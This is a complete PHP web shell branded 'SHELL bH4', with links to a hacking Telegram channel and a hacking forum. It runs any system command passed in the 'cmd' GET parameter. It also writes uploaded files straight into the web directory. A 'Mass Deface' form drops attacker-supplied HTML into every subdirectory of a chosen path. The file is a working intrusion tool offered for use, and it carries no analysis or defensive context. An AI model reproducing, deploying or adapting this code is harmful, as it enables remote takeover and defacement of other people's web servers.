<html>
<style>
	@import url('https://fonts.googleapis.com/css2?family=Metal+Mania&display=swap');
	body{
		background-color:black;
	}
	.metal-mania-regular {
		  font-family: "Metal Mania", system-ui;
		  font-weight: 400;
		  font-style: normal;
	}
	form{
		border:20px;
		border-color:red;
	}
	h1{
		color:red;
	}
	small{
		color:gray;
	}
	input{
		width:700px;background-color: black;border: 2px solid red;border-radius: 5px;color:red;
	}
	#c1{
		width:100px;background-color: black;border: 2px solid red;border-radius: 5px;color:red;margin-left: 10px;
	}
	input::placeholder{
		color:Gray;
	}
	textarea::placeholder{
		color:Gray;
	}
</style>
<body>
<h1 class="metal-mania-regular" style="margin-right: 10px;">SHELL bH4 <small class="metal-mania-regular">// coded by blackh<span style="color:Red;">4</span>wk</small></h1>
<a href="https://t.me/bh4_hacking" class="metal-mania-regular" target="_blank" style="margin-right: 10px;color:gray;font-size:20px">Telegram Channel</a>
<a href="https://turkhacks.com" class="metal-mania-regular" target="_blank" style="color:gray;font-size:20px;">TURKHACKS.COM</a>
<hr style="border: none; border-top: 2px solid red;">
<div class="box">
<form method="get">
	<span class="metal-mania-regular" style="color:red" >Command :</span><br>
	<input type="text" name="cmd" style="height:30px;" placeholder="cmd commands">
	<input type="submit" value="Execute >> " id="c1" class="metal-mania-regular">
</form>
<span class="metal-mania-regular" style="color:red">OUTPUT :</span><br>
<textarea style="background-color:black;border:2px solid red;color:red;border-radius:10px;width:700px;height:200px;resize:none;" placeholder="output of execution" readonly><?php if(isset($_GET["cmd"])){$cmd = exec($_GET["cmd"]); echo $cmd;}?></textarea><br><br>
<form method="post" enctype="multipart/form-data">
	<input type="file" name="upload" class="metal-mania-regular">
	<input type="submit" class="metal-mania-regular" id="c1" value="Upload">
</form>
<span class="metal-mania-regular" style="color:red">Mass Deface :</span><br>
<form action = "<?php basename($_SERVER['PHP_SELF']);?>" method="POST">
	<span class="metal-mania-regular" style="color:red;">╰┈➤ Main Directory : </span><input type="text" style="color:Red;" value='<?php echo getcwd() . "/"?>' name="defacedir"><br />
	<span class="metal-mania-regular" style="color:red;">╰┈➤ Defacement Url : </span><input type="text" style="color:Red;" value='bh4.html' name="defaceurl"><br />
	<span class="metal-mania-regular" style="color:red;">╰┈➤ Index Code : </span><br />
	<textarea name="index" style="background-color:black;border:2px solid red;color:red;border-radius:10px;width:700px;height:200px;resize:none;"></textarea><br /><br />
	<input type="submit" class="metal-mania-regular" style="margin-left:300px;" id="c1" value="DEFACE">
</body>
</html>
<?php

if(isset($_FILES["upload"])){
	$target_dir = "./";
	$filename = $target_dir . basename($_FILES["upload"]["name"]);
	if(move_uploaded_file($_FILES["upload"]["tmp_name"], $filename)){
		echo '<br>';
		echo "<a href='{$filename}' class='metal-mania-regular' style='color:red;font-size:20px'>Go To File</a>";
	}
}
if(isset($_POST["defacedir"]) && isset($_POST["defaceurl"]) && isset($_POST["index"])){
	$dir = $_POST["defacedir"];
	$url = $_POST["defaceurl"];
	$index = $_POST["index"];
	echo '<br />
	<span class="metal-mania-regular" style="color:red;">╰┈➤ DEFACED ✅️ : </span><br />
	<textarea name="defaced" style="background-color:black;border:2px solid red;color:red;border-radius:10px;width:700px;height:200px;resize:none;" readonly>';
	if(is_dir($dir)){
		if($open = opendir($dir)){
			while(($file = readdir($open)) !== false){
				if(filetype($dir.$file) == "dir"){
					$path = $dir.$file."/".$url;
					$deface = file_put_contents($path,$index . PHP_EOL);
					echo $path ."✅️\n";
				}
			}
		}
	}
	closedir($open);
	echo '</textarea>';

}
?>
